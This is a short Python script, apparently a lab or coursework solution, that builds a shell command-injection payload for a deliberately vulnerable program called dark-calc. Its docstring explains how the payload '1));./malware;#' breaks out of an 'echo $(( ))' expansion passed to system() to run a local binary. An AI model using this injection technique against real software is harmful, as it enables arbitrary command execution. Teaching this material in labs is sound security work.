#!/usr/bin/env python3
"""Task 1: build the payload for attack/dark-calc.

eval() wraps the first 15 bytes of our input as ``echo $((<input>))`` and
hands the result to system().  Breaking out of the arithmetic expansion lets
us run an arbitrary command:

    echo $((1));./malware;#))
          ^^^ ^^^^^^^^^^ ^^^
           |      |        comment out the trailing "))"
           |      run the real payload
           close the arithmetic expression, make it valid

`./malware` is resolved relative to dark-calc's working directory, so the
binary has to be run from inside attack/ (the CI harness does exactly that).
"""
import sys

PAYLOAD = b"1));./malware;#\n"

sys.stdout.buffer.write(PAYLOAD)
